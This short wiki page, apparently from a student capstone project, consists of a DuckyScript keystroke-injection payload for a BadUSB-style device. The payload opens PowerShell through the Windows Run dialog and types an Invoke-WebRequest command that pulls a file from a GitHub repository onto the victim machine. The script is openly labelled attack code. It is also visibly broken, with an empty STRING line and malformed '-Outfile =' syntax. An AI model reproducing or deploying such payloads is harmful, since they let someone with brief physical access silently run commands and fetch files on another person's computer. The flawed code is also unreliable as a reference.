# Attack code page
<details>

<summary>Opening powerhshell and going to our Wiki</summary>

Created 12/3/25
```
REM Example Modifier Key Combo Keystroke Injection for Windows
ATTACKMODE HID STORAGE
DELAY 250
WINDOWS-r
DELAY 500
STRING powershell.exe
DELAY 500
ENTER
DELAY 500
STRING 
DELAY 1000
STRING Invoke-WebRequest -Uri https://github.com/GavinFrancisco/Capstone-Wiki---CCC-410/blob/main/testing -Outfile = C:\Users\
DELAY 500
ENTER
```

</details>
